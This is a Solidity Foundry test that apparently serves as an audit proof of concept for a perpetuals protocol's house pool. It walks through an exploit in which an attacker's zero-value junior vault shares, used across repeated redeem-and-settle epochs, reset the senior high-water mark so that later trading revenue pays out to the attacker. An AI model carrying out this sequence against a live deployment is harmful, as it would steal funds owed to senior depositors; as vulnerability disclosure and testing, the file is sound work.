// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

import {HousePoolTestBase} from "target/perps/test/perps/shared/HousePoolTestBase.sol";
import {CfdTypes} from "@plether/perps/CfdTypes.sol";
import {OrderV3Types} from "@plether/perps/OrderV3Types.sol";

contract PocTest is HousePoolTestBase {
    address constant ATTACKER = address(0xBAD);
    address constant KEEPER = address(0xB0B0);
    address constant RECOVERY_TRADER = address(0xBEEF);

    function test_repeated_reconcile_overwrites_senior_high_water_mark_PoC_RepeatedRecapSettlementStealsSeniorRecovery() public {
        _fundSenior(alice, 100_000e6);
        _fundJunior(bob, 100_000e6);
        _finishAsyncCooldown(juniorVault, bob);

        address longWinner = address(0xA110);
        address shortWinner = address(0xA220);
        uint256 opposingSize = 200_000e18;
        _fundTrader(longWinner, 10_000e6);
        _fundTrader(shortWinner, 10_000e6);
        _trade(longWinner, CfdTypes.Side.LONG, opposingSize, 5000e6, 1e8, false);
        _trade(shortWinner, CfdTypes.Side.SHORT, opposingSize, 5000e6, 1e8, false);
        _trade(longWinner, CfdTypes.Side.LONG, opposingSize, 0, 1e6, true);
        _trade(shortWinner, CfdTypes.Side.SHORT, opposingSize, 0, 2e8, true);

        uint256 claim = engine.traderClaimBalanceAssets(shortWinner);
        assertGt(claim, 0);
        assertTrue(engine.degradedMode());
        engine.clearDegradedMode();

        uint256 juniorShares = juniorVault.balanceOf(bob);
        uint256 wipeEpoch = _requestAsyncRedeem(juniorVault, bob, juniorShares);
        _settle(wipeEpoch);
        assertEq(pool.seniorPrincipal(), 0);
        assertEq(pool.juniorPrincipal(), 0);
        _refund(wipeEpoch, bob, juniorShares);

        // Transfer the zero-NAV shares to a fresh attacker.
        _finishAsyncCooldown(juniorVault, bob);
        vm.prank(bob);
        juniorVault.transfer(ATTACKER, juniorShares);

        uint256 rawBefore = pool.rawAssets();
        uint256 recap = 2 * (claim - rawBefore);
        settlementToken.mint(address(this), recap);
        settlementToken.approve(address(engine), recap);
        engine.recapitalizePool(recap);

        _finishAsyncCooldown(juniorVault, ATTACKER);
        uint256 firstEpoch = _requestAsyncRedeem(juniorVault, ATTACKER, juniorShares);
        _settle(firstEpoch);
        uint256 backedHalf = recap / 2;
        assertApproxEqAbs(pool.seniorPrincipal(), backedHalf, 1);
        assertEq(pool.seniorHighWaterMark(), recap);
        _refund(firstEpoch, ATTACKER, juniorShares);

        // No balance, mark or liability input changes between these passes.
        _finishAsyncCooldown(juniorVault, ATTACKER);
        uint256 secondEpoch = _requestAsyncRedeem(juniorVault, ATTACKER, juniorShares);
        _settle(secondEpoch);
        assertApproxEqAbs(pool.seniorPrincipal(), backedHalf, 1);
        assertApproxEqAbs(pool.seniorHighWaterMark(), backedHalf, 1);
        _refund(secondEpoch, ATTACKER, juniorShares);

        vm.prank(shortWinner);
        engine.settleTraderClaim(shortWinner);

        // Ordinary trading revenue should restore the erased Senior gap. Instead,
        // the corrupted HWM routes it to Junior and funds the attacker.
        _fundTrader(RECOVERY_TRADER, 5000e6);
        _trade(RECOVERY_TRADER, CfdTypes.Side.LONG, 10_000e18, 2000e6, 1e8, false);
        _trade(RECOVERY_TRADER, CfdTypes.Side.LONG, 10_000e18, 0, 1.2e8, true);

        uint256 seniorBefore = pool.seniorPrincipal();
        _finishAsyncCooldown(juniorVault, ATTACKER);
        uint256 recoveryEpoch = _requestAsyncRedeem(juniorVault, ATTACKER, juniorShares);
        _settle(recoveryEpoch);
        assertEq(pool.seniorPrincipal(), seniorBefore);

        uint256 fundedShares = juniorVault.claimableRedeemRequest(recoveryEpoch, ATTACKER);
        uint256 payout = juniorVault.claimableRedeemAssets(recoveryEpoch, ATTACKER);
        assertGt(payout, 0);
        vm.prank(ATTACKER);
        juniorVault.claimRedeem(recoveryEpoch, fundedShares, ATTACKER, ATTACKER);
        assertEq(settlementToken.balanceOf(ATTACKER), payout);
    }

    function _trade(
        address account,
        CfdTypes.Side side,
        uint256 size,
        uint256 margin,
        uint256 price,
        bool close
    ) internal {
        vm.prank(account);
        uint64 id = router.commitOrder(side, size, margin, 0, close);
        vm.prank(KEEPER);
        OrderV3Types.ExecutionResult memory result = router.executeOrder(id, _mockPythUpdateData(price));
        assertEq(uint8(result.status), uint8(OrderV3Types.LifecycleStatus.Executed));
    }

    function _settle(uint256 epoch) internal {
        vm.warp(pool.lpEpochStart(epoch));
        _refreshMarkForAsyncSettlement();
        pool.settleLpEpoch(0, 0);
    }

    function _refund(uint256 epoch, address owner, uint256 shares) internal {
        assertEq(juniorVault.refundableRedeemRequest(epoch, owner), shares);
        vm.prank(owner);
        assertEq(juniorVault.claimRedeemRefund(epoch, owner, owner), shares);
    }
}
